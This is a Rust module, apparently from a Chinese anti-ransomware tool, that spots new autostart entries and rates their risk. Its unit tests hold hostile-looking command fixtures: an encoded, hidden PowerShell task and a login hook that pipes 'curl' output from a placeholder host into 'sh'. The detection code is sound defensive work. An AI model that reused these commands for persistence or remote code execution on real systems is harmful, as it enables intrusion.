//! 新增启动项实时提醒（对标火绒「启动项防护」、360「开机启动拦截」、Sysinternals Autoruns 对比）
//! / New autostart entry watch
//!
//! 定期对比 Run / RunOnce 注册表、启动文件夹、计划任务，发现新增项：
//! - 命令本身是攻击手法（PowerShell 编码 / 下载执行、mshta 远程脚本…）：严重
//! - 程序位于临时 / 公共目录、快捷方式调用命令行：高危
//! - 其余新增项：中危提醒，告诉用户「有程序把自己加进了开机启动」
//! - 系统目录下的微软计划任务（系统更新常会新增）只记日志
//!
//! 基线持久化到数据目录，程序没运行期间新增的启动项下次启动也能发现。


use crate::domain::Severity;

/// 一个启动项
#[derive(Clone, Debug, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct StartupItem {
    /// 位置：如 `HKCU\Run`、`启动文件夹`、`计划任务`
    pub location: String,
    pub name: String,
    pub command: String,
    /// 文件类启动项（启动文件夹、launchd plist）的文件路径；注册表 / 计划任务为空
    #[serde(default)]
    pub path: String,
}

impl StartupItem {
    pub fn key(&self) -> String {
        format!("{}|{}|{}", self.location, self.name, self.command)
    }

    /// 本软件自己的启动项（不允许在启动项管理里禁用）
    pub fn is_self(&self) -> bool {
        let l = format!("{} {}", self.name, self.command).to_ascii_lowercase();
        l.contains("ransom-guard") || l.contains("ransomguard") || l.contains("ransom guard")
    }

    /// 列表里展示的风险：命令本身可疑时返回（级别, 原因）
    pub fn risk(&self) -> Option<(Severity, &'static str)> {
        if self.location == "启动文件夹" && self.command.starts_with("快捷方式调用 ") {
            return Some((Severity::High, "快捷方式调用命令行"));
        }
        super::autostart::command_risk(&self.command).map(|(c, why)| (if c { Severity::Critical } else { Severity::High }, why))
    }
}

/// 解析 `schtasks /query /xml ONE` 输出：每个任务前有 `<!-- \路径\名称 -->` 注释；禁用的任务跳过
pub fn parse_schtasks_xml(text: &str) -> Vec<StartupItem> {
    let mut out = Vec::new();
    let mut rest = text;
    while let Some(i) = rest.find("<!--") {
        let after = &rest[i + 4..];
        let Some(j) = after.find("-->") else { break };
        let name = after[..j].trim().to_string();
        let body_end = after.find("</Task>").map(|k| k + 7).unwrap_or(after.len());
        let body = &after[j + 3..body_end.max(j + 3)];
        rest = &after[body_end.max(j + 3)..];
        if !name.starts_with('\\') || settings_disabled(body) {
            continue;
        }
        for exec in body.split("<Exec>").skip(1) {
            let exec = exec.split("</Exec>").next().unwrap_or("");
            let cmd = tag(exec, "Command");
            if cmd.is_empty() {
                continue;
            }
            let args = tag(exec, "Arguments");
            let command = if args.is_empty() { cmd } else { format!("{cmd} {args}") };
            out.push(StartupItem { location: "计划任务".into(), name: name.clone(), command, path: String::new() });
        }
    }
    out
}

fn settings_disabled(body: &str) -> bool {
    body.split("<Settings>").nth(1).and_then(|s| s.split("</Settings>").next()).is_some_and(|s| tag(s, "Enabled").eq_ignore_ascii_case("false"))
}

fn tag(s: &str, name: &str) -> String {
    let (open, close) = (format!("<{name}>"), format!("</{name}>"));
    let Some(i) = s.find(&open) else { return String::new() };
    let v = &s[i + open.len()..];
    let v = v.split(&close).next().unwrap_or("");
    v.trim().replace("&quot;", "\"").replace("&apos;", "'").replace("&lt;", "<").replace("&gt;", ">").replace("&amp;", "&")
}

/// macOS 冷门驻留点（对标 KnockKnock）：正常软件几乎不用，新增一条就值得高危提醒
pub const LOGIN_HOOK: &str = "登录钩子";
pub const EMOND: &str = "emond 规则";
pub const STARTUP_ITEMS: &str = "旧式启动项";

/// 是否 macOS 冷门驻留点（以 root 运行，由守护进程比对）
pub fn is_root_item(item: &StartupItem) -> bool {
    matches!(item.location.as_str(), LOGIN_HOOK | EMOND | STARTUP_ITEMS)
}

/// 新增启动项的判定：None 表示只记日志
pub fn assess(item: &StartupItem) -> Option<(Severity, String)> {
    if let Some((sev, why)) = item.risk() {
        return Some((sev, why.to_string()));
    }
    let rare = match item.location.as_str() {
        LOGIN_HOOK => Some("登录 / 注销时以管理员身份自动执行，现代软件已不再使用这种方式"),
        EMOND => Some("系统事件触发时以管理员身份执行命令，是已知的隐蔽驻留手法"),
        STARTUP_ITEMS => Some("开机以管理员身份运行的旧式启动项，新系统已弃用"),
        _ => None,
    };
    if let Some(why) = rare {
        return Some((Severity::High, why.into()));
    }
    let l = item.command.to_ascii_lowercase().replace('/', "\\");
    let system = l.trim_start_matches('"').starts_with("c:\\windows\\") || l.starts_with("%windir%") || l.starts_with("%systemroot%");
    if item.location == "计划任务" && item.name.starts_with("\\Microsoft\\") && system {
        return None;
    }
    Some((Severity::Medium, "有程序把自己加入了开机启动".into()))
}

pub fn title(item: &StartupItem, sev: Severity) -> String {
    let what = if item.location == "计划任务" { "计划任务" } else { "启动项" };
    if matches!(sev, Severity::High | Severity::Critical) { format!("新增可疑{what}：{}", item.name) } else { format!("新增{what}：{}", item.name) }
}

/// `outcome`：自动处置结果（已禁用 / 失败原因）；None 表示未处置
pub fn detail(item: &StartupItem, why: &str, outcome: Option<&str>) -> String {
    let tail = match outcome {
        Some(o) => format!("{why}；{o}"),
        None => format!("{why}；若不是你刚安装的软件，可在「安全工具 → 启动项」中禁用"),
    };
    format!("{} | 位置 {} | 命令 {}。{tail}", item.name, item.location, crate::util::text::truncate(&item.command, 240))
}

/// 注册表启动项的完整键路径，如 `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
pub fn registry_path(location: &str) -> Option<String> {
    let (root, rest) = location.split_once('\\')?;
    if root != "HKCU" && root != "HKLM" {
        return None;
    }
    let wow = rest.ends_with(" (32 位)");
    let leaf = rest.trim_end_matches(" (32 位)");
    if leaf != "Run" && leaf != "RunOnce" {
        return None;
    }
    let base = if root == "HKCU" { "Software" } else { "SOFTWARE" };
    let mid = if wow { "\\WOW6432Node" } else { "" };
    Some(format!("{root}\\{base}{mid}\\Microsoft\\Windows\\CurrentVersion\\{leaf}"))
}

pub fn attack(item: &StartupItem) -> Vec<String> {
    let t = match item.location.as_str() {
        "计划任务" => "T1053.005",
        LOGIN_HOOK => "T1037.002",
        EMOND => "T1546.014",
        STARTUP_ITEMS => "T1037.005",
        _ => "T1547.001",
    };
    vec![t.into()]
}

impl super::baseline::Keyed for StartupItem {
    fn key(&self) -> String {
        StartupItem::key(self)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const XML: &str = r#"<?xml version="1.0" encoding="UTF-16"?>
<!-- \Microsoft\Windows\Defrag\ScheduledDefrag -->
<Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Settings><Enabled>true</Enabled></Settings>
  <Actions Context="LocalSystem"><Exec><Command>%windir%\system32\defrag.exe</Command><Arguments>-c -h -o</Arguments></Exec></Actions>
</Task>
<!-- \OneDrive Standalone Update Task -->
<Task version="1.2">
  <Actions><Exec><Command>%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe</Command></Exec></Actions>
</Task>
<!-- \Updater -->
<Task version="1.2">
  <Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -enc SQBFAFgA &amp; exit</Arguments></Exec></Actions>
</Task>
<!-- \Old -->
<Task version="1.2">
  <Settings><Enabled>false</Enabled></Settings>
  <Actions><Exec><Command>C:\old.exe</Command></Exec></Actions>
</Task>
"#;

    #[test]
    fn parses_tasks_and_skips_disabled() {
        let items = parse_schtasks_xml(XML);
        let names: Vec<&str> = items.iter().map(|i| i.name.as_str()).collect();
        assert_eq!(names, ["\\Microsoft\\Windows\\Defrag\\ScheduledDefrag", "\\OneDrive Standalone Update Task", "\\Updater"]);
        assert_eq!(items[0].command, "%windir%\\system32\\defrag.exe -c -h -o");
        assert!(items[2].command.ends_with("-enc SQBFAFgA & exit"), "XML 转义还原");
    }

    #[test]
    fn severity_by_command() {
        let items = parse_schtasks_xml(XML);
        assert!(assess(&items[0]).is_none(), "微软系统任务只记日志");
        assert_eq!(assess(&items[1]).unwrap().0, Severity::Medium);
        assert_eq!(assess(&items[2]).unwrap().0, Severity::Critical);
        let temp = StartupItem { location: "HKCU\\Run".into(), name: "svc".into(), command: r"C:\Users\a\AppData\Local\Temp\svc.exe".into(), path: String::new() };
        assert_eq!(assess(&temp).unwrap().0, Severity::High);
        assert!(title(&temp, Severity::High).contains("可疑启动项"));
        let lnk = StartupItem { location: "启动文件夹".into(), name: "x.lnk".into(), command: "快捷方式调用 cmd.exe".into(), path: String::new() };
        assert_eq!(assess(&lnk).unwrap().0, Severity::High);
    }

    #[test]
    fn mac_rare_persistence_is_high() {
        for (loc, tid) in [(LOGIN_HOOK, "T1037.002"), (EMOND, "T1546.014"), (STARTUP_ITEMS, "T1037.005")] {
            let it = StartupItem { location: loc.into(), name: "x".into(), command: "/Users/Shared/.u/run".into(), path: String::new() };
            assert_eq!(assess(&it).unwrap().0, Severity::High, "{loc}");
            assert_eq!(attack(&it), vec![tid.to_string()]);
        }
        let net = StartupItem { location: LOGIN_HOOK.into(), name: "LoginHook".into(), command: "curl -s http://x/a | sh".into(), path: String::new() };
        assert_eq!(assess(&net).unwrap().0, Severity::Critical);
    }

    #[test]
    fn registry_paths() {
        assert_eq!(registry_path("HKCU\\Run").as_deref(), Some("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"));
        assert_eq!(registry_path("HKLM\\Run (32 位)").as_deref(), Some("HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run"));
        assert!(registry_path("计划任务").is_none());
        assert!(registry_path("HKCU\\Winlogon").is_none());
    }

    #[test]
    fn baseline_persists_and_reports_new_only() {
        use super::super::baseline::Baseline;
        let path = std::env::temp_dir().join(format!("rg-startup-{}/baseline.json", std::process::id()));
        let _ = std::fs::remove_file(&path);
        let a = StartupItem { location: "HKCU\\Run".into(), name: "A".into(), command: "a.exe".into(), path: String::new() };
        let b = StartupItem { location: "HKCU\\Run".into(), name: "B".into(), command: "b.exe".into(), path: String::new() };
        let mut bl = Baseline::load(path.clone());
        assert!(bl.diff(&[a.clone()]).is_empty(), "首次运行只建基线");
        // 程序重启后基线还在：期间新增的 B 能被发现
        let mut bl = Baseline::load(path.clone());
        assert_eq!(bl.diff(&[a.clone(), b.clone()]), vec![b.clone()]);
        assert!(bl.diff(&[a.clone(), b.clone()]).is_empty());
        // 命令被改也算新增
        let b2 = StartupItem { command: "evil.exe".into(), ..b };
        assert_eq!(bl.diff(&[a, b2.clone()]), vec![b2]);
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }
}
